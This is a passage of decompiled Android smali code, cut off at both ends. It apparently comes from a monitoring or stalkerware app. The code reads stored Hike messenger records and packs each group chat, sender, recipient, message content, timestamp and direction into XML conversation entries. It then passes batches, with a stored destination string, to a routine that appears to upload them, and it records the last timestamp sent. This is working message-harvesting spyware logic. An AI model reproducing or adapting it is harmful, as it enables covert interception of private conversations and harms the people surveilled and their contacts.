    .line 132
    .line 133
    sget-boolean v1, Lw/f;->g:Z

    .line 134
    .line 135
    if-eqz v1, :cond_2

    .line 136
    .line 137
    const-string v1, "hikelogs"

    .line 138
    .line 139
    const-string v2, "RecType"

    .line 140
    .line 141
    sget-object v4, Lw/f;->f:Ljava/lang/String;

    .line 142
    .line 143
    const-string v5, "content"

    .line 144
    .line 145
    move-object v8, v14

    .line 146
    move-object v6, v9

    .line 147
    move-object v9, v1

    .line 148
    move v1, v10

    .line 149
    move-object v10, v2

    .line 150
    move-object v2, v11

    .line 151
    move-object v11, v4

    .line 152
    const/4 v4, 0x0

    .line 153
    move-object v12, v5

    .line 154
    move v5, v13

    .line 155
    move-object/from16 v13, v16

    .line 156
    .line 157
    invoke-virtual/range {v8 .. v13}, Ln1/c;->R(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 158
    .line 159
    .line 160
    goto :goto_3

    .line 161
    :cond_2
    const/4 v4, 0x0

    .line 162
    sput-boolean v4, Lw/f;->g:Z

    .line 163
    .line 164
    :cond_3
    :goto_2
    const/4 v10, 0x0

    .line 165
    goto/16 :goto_9

    .line 166
    .line 167
    :cond_4
    move-object v6, v9

    .line 168
    move v1, v10

    .line 169
    move-object v2, v11

    .line 170
    move v5, v13

    .line 171
    const/4 v4, 0x0

    .line 172
    :goto_3
    new-instance v8, Ljava/lang/StringBuilder;

    .line 173
    .line 174
    invoke-direct {v8}, Ljava/lang/StringBuilder;-><init>()V

    .line 175
    .line 176
    .line 177
    const-string v9, "<Conversation><GroupChat>"

    .line 178
    .line 179
    invoke-virtual {v8, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 180
    .line 181
    .line 182
    iget-object v9, v6, Lj1/u;->n:Ljava/lang/String;

    .line 183
    .line 184
    invoke-static {v9}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 185
    .line 186
    .line 187
    move-result-object v9

    .line 188
    invoke-virtual {v8, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 189
    .line 190
    .line 191
    const-string v9, "</GroupChat><Sender>"

    .line 192
    .line 193
    invoke-virtual {v8, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 194
    .line 195
    .line 196
    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 197
    .line 198
    .line 199
    move-result-object v8

    .line 200
    new-instance v9, Ljava/lang/StringBuilder;

    .line 201
    .line 202
    invoke-direct {v9}, Ljava/lang/StringBuilder;-><init>()V

    .line 203
    .line 204
    .line 205
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 206
    .line 207
    .line 208
    iget-object v8, v6, Lj1/u;->b:Ljava/lang/String;

    .line 209
    .line 210
    invoke-static {v8}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 211
    .line 212
    .line 213
    move-result-object v8

    .line 214
    invoke-static {v8}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 215
    .line 216
    .line 217
    move-result-object v8

    .line 218
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 219
    .line 220
    .line 221
    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 222
    .line 223
    .line 224
    move-result-object v8

    .line 225
    new-instance v9, Ljava/lang/StringBuilder;

    .line 226
    .line 227
    invoke-direct {v9}, Ljava/lang/StringBuilder;-><init>()V

    .line 228
    .line 229
    .line 230
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 231
    .line 232
    .line 233
    const-string v8, "</Sender><Recipient>"

    .line 234
    .line 235
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 236
    .line 237
    .line 238
    iget-object v8, v6, Lj1/u;->k:Ljava/lang/String;

    .line 239
    .line 240
    invoke-static {v8}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 241
    .line 242
    .line 243
    move-result-object v8

    .line 244
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 245
    .line 246
    .line 247
    const-string v8, "</Recipient><Content>"

    .line 248
    .line 249
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 250
    .line 251
    .line 252
    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 253
    .line 254
    .line 255
    move-result-object v8

    .line 256
    iget-object v9, v6, Lj1/u;->m:Ljava/lang/String;

    .line 257
    .line 258
    const-string v10, "1"

    .line 259
    .line 260
    invoke-virtual {v9, v10}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 261
    .line 262
    .line 263
    move-result v9

    .line 264
    if-nez v9, :cond_6

    .line 265
    .line 266
    iget-object v9, v6, Lj1/u;->c:Ljava/lang/String;

    .line 267
    .line 268
    invoke-static {v0, v9}, Lw/f;->V(Landroid/content/Context;Ljava/lang/String;)Ljava/lang/String;

    .line 269
    .line 270
    .line 271
    move-result-object v10

    .line 272
    if-nez v10, :cond_5

    .line 273
    .line 274
    move v12, v1

    .line 275
    move-object v11, v2

    .line 276
    move v8, v5

    .line 277
    move-object/from16 v16, v9

    .line 278
    .line 279
    goto/16 :goto_1

    .line 280
    .line 281
    :cond_5
    new-instance v11, Ljava/lang/StringBuilder;

    .line 282
    .line 283
    invoke-direct {v11}, Ljava/lang/StringBuilder;-><init>()V

    .line 284
    .line 285
    .line 286
    invoke-virtual {v11, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 287
    .line 288
    .line 289
    invoke-virtual {v11, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 290
    .line 291
    .line 292
    invoke-virtual {v11}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 293
    .line 294
    .line 295
    move-result-object v8

    .line 296
    move-object/from16 v16, v9

    .line 297
    .line 298
    goto :goto_4

    .line 299
    :cond_6
    new-instance v9, Ljava/lang/StringBuilder;

    .line 300
    .line 301
    invoke-direct {v9}, Ljava/lang/StringBuilder;-><init>()V

    .line 302
    .line 303
    .line 304
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 305
    .line 306
    .line 307
    iget-object v8, v6, Lj1/u;->c:Ljava/lang/String;

    .line 308
    .line 309
    invoke-static {v8}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 310
    .line 311
    .line 312
    move-result-object v8

    .line 313
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 314
    .line 315
    .line 316
    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 317
    .line 318
    .line 319
    move-result-object v8

    .line 320
    :goto_4
    new-instance v9, Ljava/lang/StringBuilder;

    .line 321
    .line 322
    invoke-direct {v9}, Ljava/lang/StringBuilder;-><init>()V

    .line 323
    .line 324
    .line 325
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 326
    .line 327
    .line 328
    const-string v8, "</Content><TimeStamp>"

    .line 329
    .line 330
    invoke-virtual {v9, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 331
    .line 332
    .line 333
    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 334
    .line 335
    .line 336
    move-result-object v8

    .line 337
    iget-object v9, v6, Lj1/u;->d:Ljava/lang/String;

    .line 338
    .line 339
    const-string v10, ""

    .line 340
    .line 341
    invoke-virtual {v9, v10}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 342
    .line 343
    .line 344
    move-result v9

    .line 345
    if-eqz v9, :cond_7

    .line 346
    .line 347
    move-object v13, v2

    .line 348
    goto :goto_6

    .line 349
    :cond_7
    iget-object v11, v6, Lj1/u;->d:Ljava/lang/String;

    .line 350
    .line 351
    invoke-virtual {v11}, Ljava/lang/String;->length()I

    .line 352
    .line 353
    .line 354
    move-result v2

    .line 355
    const/16 v9, 0xd

    .line 356
    .line 357
    if-ne v2, v9, :cond_8

    .line 358
    .line 359
    new-instance v2, Ljava/lang/StringBuilder;

    .line 360
    .line 361
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 362
    .line 363
    .line 364
    invoke-virtual {v2, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 365
    .line 366
    .line 367
    const-string v8, ""

    .line 368
    .line 369
    invoke-virtual {v2, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 370
    .line 371
    .line 372
    iget-object v8, v6, Lj1/u;->d:Ljava/lang/String;

    .line 373
    .line 374
    invoke-static {v8}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 375
    .line 376
    .line 377
    move-result-wide v8

    .line 378
    long-to-double v8, v8

    .line 379
    const-wide v12, 0x3f50624dd2f1a9fcL    # 0.001

    .line 380
    .line 381
    .line 382
    .line 383
    .line 384
    mul-double v8, v8, v12

    .line 385
    .line 386
    double-to-long v8, v8

    .line 387
    invoke-virtual {v2, v8, v9}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 388
    .line 389
    .line 390
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 391
    .line 392
    .line 393
    move-result-object v8

    .line 394
    :goto_5
    move-object v13, v11

    .line 395
    goto :goto_6

    .line 396
    :cond_8
    new-instance v2, Ljava/lang/StringBuilder;

    .line 397
    .line 398
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 399
    .line 400
    .line 401
    invoke-virtual {v2, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 402
    .line 403
    .line 404
    iget-object v8, v6, Lj1/u;->d:Ljava/lang/String;

    .line 405
    .line 406
    invoke-virtual {v2, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 407
    .line 408
    .line 409
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 410
    .line 411
    .line 412
    move-result-object v8

    .line 413
    goto :goto_5

    .line 414
    :goto_6
    new-instance v2, Ljava/lang/StringBuilder;

    .line 415
    .line 416
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 417
    .line 418
    .line 419
    invoke-virtual {v2, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 420
    .line 421
    .line 422
    const-string v8, "</TimeStamp><Flag>"

    .line 423
    .line 424
    invoke-virtual {v2, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 425
    .line 426
    .line 427
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 428
    .line 429
    .line 430
    move-result-object v2

    .line 431
    new-instance v8, Ljava/lang/StringBuilder;

    .line 432
    .line 433
    invoke-direct {v8}, Ljava/lang/StringBuilder;-><init>()V

    .line 434
    .line 435
    .line 436
    invoke-virtual {v8, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 437
    .line 438
    .line 439
    iget-object v2, v6, Lj1/u;->a:Ljava/lang/String;

    .line 440
    .line 441
    const-string v9, "Incoming"

    .line 442
    .line 443
    invoke-virtual {v2, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 444
    .line 445
    .line 446
    move-result v2

    .line 447
    xor-int/lit8 v2, v2, 0x1

    .line 448
    .line 449
    invoke-virtual {v8, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 450
    .line 451
    .line 452
    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 453
    .line 454
    .line 455
    move-result-object v2

    .line 456
    new-instance v8, Ljava/lang/StringBuilder;

    .line 457
    .line 458
    invoke-direct {v8}, Ljava/lang/StringBuilder;-><init>()V

    .line 459
    .line 460
    .line 461
    invoke-virtual {v8, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 462
    .line 463
    .line 464
    const-string v2, "</Flag><AppName>24</AppName><log_type>1</log_type></Conversation>"

    .line 465
    .line 466
    invoke-virtual {v8, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 467
    .line 468
    .line 469
    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 470
    .line 471
    .line 472
    move-result-object v2

    .line 473
    new-instance v8, Ljava/lang/StringBuilder;

    .line 474
    .line 475
    invoke-direct {v8}, Ljava/lang/StringBuilder;-><init>()V

    .line 476
    .line 477
    .line 478
    invoke-virtual {v8, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 479
    .line 480
    .line 481
    invoke-virtual {v8, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 482
    .line 483
    .line 484
    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 485
    .line 486
    .line 487
    move-result-object v3

    .line 488
    iget-object v2, v6, Lj1/u;->m:Ljava/lang/String;

    .line 489
    .line 490
    const-string v8, "1"

    .line 491
    .line 492
    invoke-virtual {v2, v8}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 493
    .line 494
    .line 495
    move-result v2

    .line 496
    if-nez v2, :cond_a

    .line 497
    .line 498
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    .line 499
    .line 500
    .line 501
    move-result v2

    .line 502
    if-lez v2, :cond_a

    .line 503
    .line 504
    sget-object v8, Ll/e;->o:Ljava/lang/String;

    .line 505
    .line 506
    new-instance v2, Ljava/lang/StringBuilder;

    .line 507
    .line 508
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 509
    .line 510
    .line 511
    const-string v9, " hike "

    .line 512
    .line 513
    invoke-virtual {v2, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 514
    .line 515
    .line 516
    invoke-virtual {v2, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 517
    .line 518
    .line 519
    const-string v9, "\nvoice"

    .line 520
    .line 521
    invoke-virtual {v2, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 522
    .line 523
    .line 524
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 525
    .line 526
    .line 527
    move-result-object v9

    .line 528
    iget-object v10, v6, Lj1/u;->m:Ljava/lang/String;

    .line 529
    .line 530
    move v12, v1

    .line 531
    move-object/from16 v1, p3

    .line 532
    .line 533
    move-object/from16 v2, p2

    .line 534
    .line 535
    const/4 v11, 0x0

    .line 536
    move-object v4, v8

    .line 537
    move v8, v5

    .line 538
    move-object v5, v9

    .line 539
    move-object v9, v6

    .line 540
    move-object v6, v10

    .line 541
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 542
    .line 543
    .line 544
    move-result v1

    .line 545
    sput-boolean v1, Lw/f;->g:Z

    .line 546
    .line 547
    const-string v1, ""

    .line 548
    .line 549
    sget-boolean v2, Lw/f;->g:Z

    .line 550
    .line 551
    if-eqz v2, :cond_9

    .line 552
    .line 553
    const-string v2, "hikelogs"

    .line 554
    .line 555
    const-string v10, "RecType"

    .line 556
    .line 557
    sget-object v3, Lw/f;->f:Ljava/lang/String;

    .line 558
    .line 559
    const-string v4, "content"

    .line 560
    .line 561
    move v6, v8

    .line 562
    move-object v8, v14

    .line 563
    move-object v5, v9

    .line 564
    move-object v9, v2

    .line 565
    const/4 v2, 0x0

    .line 566
    move-object v11, v3

    .line 567
    move v3, v12

    .line 568
    move-object v12, v4

    .line 569
    move-object v4, v13

    .line 570
    move-object/from16 v13, v16

    .line 571
    .line 572
    invoke-virtual/range {v8 .. v13}, Ln1/c;->R(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 573
    .line 574
    .line 575
    move v12, v3

    .line 576
    move-object v3, v1

    .line 577
    goto :goto_7

    .line 578
    :cond_9
    const/4 v2, 0x0

    .line 579
    sput-boolean v2, Lw/f;->g:Z

    .line 580
    .line 581
    goto/16 :goto_2

    .line 582
    .line 583
    :cond_a
    move v12, v1

    .line 584
    move-object v4, v13

    .line 585
    const/4 v2, 0x0

    .line 586
    move-object/from16 v17, v6

    .line 587
    .line 588
    move v6, v5

    .line 589
    move-object/from16 v5, v17

    .line 590
    .line 591
    :goto_7
    iget-object v1, v5, Lj1/u;->m:Ljava/lang/String;

    .line 592
    .line 593
    const-string v5, "1"

    .line 594
    .line 595
    invoke-virtual {v1, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 596
    .line 597
    .line 598
    move-result v1

    .line 599
    if-eqz v1, :cond_10

    .line 600
    .line 601
    if-nez v12, :cond_c

    .line 602
    .line 603
    sget-object v5, Ll/e;->o:Ljava/lang/String;

    .line 604
    .line 605
    new-instance v1, Ljava/lang/StringBuilder;

    .line 606
    .line 607
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 608
    .line 609
    .line 610
    const-string v8, " hike "

    .line 611
    .line 612
    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 613
    .line 614
    .line 615
    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 616
    .line 617
    .line 618
    const-string v8, "\n"

    .line 619
    .line 620
    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 621
    .line 622
    .line 623
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 624
    .line 625
    .line 626
    move-result-object v8

    .line 627
    const-string v9, "1"

    .line 628
    .line 629
    move-object/from16 v1, p3

    .line 630
    .line 631
    const/4 v10, 0x0

    .line 632
    move-object/from16 v2, p2

    .line 633
    .line 634
    move-object v11, v4

    .line 635
    move-object v4, v5

    .line 636
    move-object v5, v8

    .line 637
    move v8, v6

    .line 638
    move-object v6, v9

    .line 639
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 640
    .line 641
    .line 642
    move-result v1

    .line 643
    sput-boolean v1, Lw/f;->g:Z

    .line 644
    .line 645
    const-string v3, ""

    .line 646
    .line 647
    sget-boolean v1, Lw/f;->g:Z

    .line 648
    .line 649
    if-eqz v1, :cond_b

    .line 650
    .line 651
    goto :goto_8

    .line 652
    :cond_b
    sput-boolean v10, Lw/f;->g:Z

    .line 653
    .line 654
    goto :goto_9

    .line 655
    :cond_c
    move-object v11, v4

    .line 656
    move v8, v6

    .line 657
    const/4 v10, 0x0

    .line 658
    sget-boolean v1, Lw/f;->g:Z

    .line 659
    .line 660
    if-eqz v1, :cond_11

    .line 661
    .line 662
    rem-int/lit8 v1, v12, 0x64

    .line 663
    .line 664
    if-nez v1, :cond_d

    .line 665
    .line 666
    if-lt v12, v8, :cond_e

    .line 667
    .line 668
    :cond_d
    add-int/lit8 v13, v8, -0x1

    .line 669
    .line 670
    if-ne v12, v13, :cond_11

    .line 671
    .line 672
    :cond_e
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 673
    .line 674
    new-instance v1, Ljava/lang/StringBuilder;

    .line 675
    .line 676
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 677
    .line 678
    .line 679
    const-string v2, " hike "

    .line 680
    .line 681
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 682
    .line 683
    .line 684
    invoke-virtual {v1, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 685
    .line 686
    .line 687
    const-string v2, "\n"

    .line 688
    .line 689
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 690
    .line 691
    .line 692
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 693
    .line 694
    .line 695
    move-result-object v5

    .line 696
    const-string v6, "1"

    .line 697
    .line 698
    move-object/from16 v1, p3

    .line 699
    .line 700
    move-object/from16 v2, p2

    .line 701
    .line 702
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 703
    .line 704
    .line 705
    move-result v1

    .line 706
    sput-boolean v1, Lw/f;->g:Z

    .line 707
    .line 708
    const-string v3, ""

    .line 709
    .line 710
    sget-boolean v1, Lw/f;->g:Z

    .line 711
    .line 712
    if-eqz v1, :cond_f

    .line 713
    .line 714
    goto :goto_8

    .line 715
    :cond_f
    sput-boolean v10, Lw/f;->g:Z

    .line 716
    .line 717
    goto :goto_9

    .line 718
    :cond_10
    move-object v11, v4

    .line 719
    move v8, v6

    .line 720
    goto/16 :goto_1

    .line 721
    .line 722
    :cond_11
    :goto_8
    add-int/lit8 v1, v12, 0x1

    .line 723
    .line 724
    move v10, v1

    .line 725
    move v13, v8

    .line 726
    const/4 v12, 0x0

    .line 727
    goto/16 :goto_0

    .line 728
    .line 729
    :goto_9
    invoke-virtual {v15}, Ljava/util/Vector;->size()I

    .line 730
    .line 731
    .line 732
    move-result v0

    .line 733
    if-lez v0, :cond_12

    .line 734
    .line 735
    sget-boolean v0, Lw/f;->g:Z

    .line 736
    .line 737
    if-eqz v0, :cond_12

    .line 738
    .line 739
    invoke-virtual {v15, v10}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 740
    .line 741
    .line 742
    move-result-object v0

    .line 743
    check-cast v0, Lj1/u;

    .line 744
    .line 745
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 746
    .line 747
    invoke-static {v0}, Ln1/f;->I1(Ljava/lang/String;)V

    .line 748
    .line 749
    .line 750
    :cond_12
    const-string v0, ""
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 751
    .line 752
    monitor-exit v7

    .line 753
    return-object v0

    .line 754
    :goto_a
    monitor-exit v7

    .line 755
    throw v0
.end method

.method public static declared-synchronized x(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 16

    .line 1
    move-object/from16 v0, p3

    .line 2
    .line 3
    const-class v7, Lw/f;

    .line 4
    .line 5
    monitor-enter v7

    .line 6
    :try_start_0
    invoke-static/range {p3 .. p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 7
    .line 8
    .line 9
    move-result v1

    .line 10
    if-nez v1, :cond_0

    .line 11
    .line 12
    const-string v0, ""
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 13
    .line 14
    monitor-exit v7

    .line 15
    return-object v0

    .line 16
    :catchall_0
    move-exception v0

    .line 17
    goto/16 :goto_7

    .line 18
    .line 19
    :cond_0
    :try_start_1
    new-instance v1, Ljava/util/Vector;

    .line 20
    .line 21
    invoke-direct {v1}, Ljava/util/Vector;-><init>()V

    .line 22
    .line 23
    .line 24
    new-instance v1, Ln1/c;

    .line 25
    .line 26
    invoke-direct {v1, v0}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 27
    .line 28
    .line 29
    const-string v2, ""

    .line 30
    .line 31
    invoke-static {}, Ln1/f;->g0()Ljava/lang/String;

    .line 32
    .line 33
    .line 34
    move-result-object v3

    .line 35
    const-string v4, "hikelogsV112"

    .line 36
    .line 37
    const-string v5, ""

    .line 38
    .line 39
    invoke-virtual {v1, v4, v3, v5}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 40
    .line 41
    .line 42
    move-result-object v8

    .line 43
    invoke-virtual {v8}, Ljava/util/Vector;->size()I

    .line 44
    .line 45
    .line 46
    move-result v9

    .line 47
    const/4 v10, 0x0

    .line 48
    move-object v11, v3

    .line 49
    const/4 v12, 0x0

    .line 50
    move-object v3, v2

    .line 51
    :goto_0
    if-ge v12, v9, :cond_10

    .line 52
    .line 53
    invoke-virtual {v8, v12}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 54
    .line 55
    .line 56
    move-result-object v1

    .line 57
    move-object v13, v1

    .line 58
    check-cast v13, Lj1/u;

    .line 59
    .line 60
    iget-object v1, v13, Lj1/u;->m:Ljava/lang/String;

    .line 61
    .line 62
    const-string v2, "2"

    .line 63
    .line 64
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 65
    .line 66
    .line 67
    move-result v1

    .line 68
    if-nez v1, :cond_f

    .line 69
    .line 70
    iget-object v1, v13, Lj1/u;->m:Ljava/lang/String;

    .line 71
    .line 72
    const-string v2, "-1"

    .line 73
    .line 74
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 75
    .line 76
    .line 77
    move-result v1

    .line 78
    if-eqz v1, :cond_1

    .line 79
    .line 80
    goto/16 :goto_5

    .line 81
    .line 82
    :cond_1
    iget-object v1, v13, Lj1/u;->m:Ljava/lang/String;

    .line 83
    .line 84
    const-string v2, "1"

    .line 85
    .line 86
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 87
    .line 88
    .line 89
    move-result v1

    .line 90
    if-nez v1, :cond_3

    .line 91
    .line 92
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    .line 93
    .line 94
    .line 95
    move-result v1

    .line 96
    if-lez v1, :cond_3

    .line 97
    .line 98
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 99
    .line 100
    new-instance v1, Ljava/lang/StringBuilder;

    .line 101
    .line 102
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 103
    .line 104
    .line 105
    const-string v2, " hike "

    .line 106
    .line 107
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 108
    .line 109
    .line 110
    invoke-virtual {v1, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 111
    .line 112
    .line 113
    const-string v2, "\n"

    .line 114
    .line 115
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 116
    .line 117
    .line 118
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 119
    .line 120
    .line 121
    move-result-object v5

    .line 122
    const-string v6, "1"

    .line 123
    .line 124
    move-object/from16 v1, p3

    .line 125
    .line 126
    move-object/from16 v2, p2

    .line 127
    .line 128
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 129
    .line 130
    .line 131
    move-result v1

    .line 132
    sput-boolean v1, Lw/f;->g:Z

    .line 133
    .line 134
    const-string v3, ""

    .line 135
    .line 136
    sget-boolean v1, Lw/f;->g:Z

    .line 137
    .line 138
    if-eqz v1, :cond_2

    .line 139
    .line 140
    goto :goto_1

    .line 141
    :cond_2
    sput-boolean v10, Lw/f;->g:Z

    .line 142
    .line 143
    goto/16 :goto_6

    .line 144
    .line 145
    :cond_3
    :goto_1
    new-instance v1, Ljava/lang/StringBuilder;

    .line 146
    .line 147
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 148
    .line 149
    .line 150
    const-string v2, "<Conversation><GroupChat>"

    .line 151
    .line 152
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 153
    .line 154
    .line 155
    iget-object v2, v13, Lj1/u;->n:Ljava/lang/String;

    .line 156
    .line 157
    invoke-static {v2}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 158
    .line 159
    .line 160
    move-result-object v2

    .line 161
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 162
    .line 163
    .line 164
    const-string v2, "</GroupChat><Sender>"

    .line 165
    .line 166
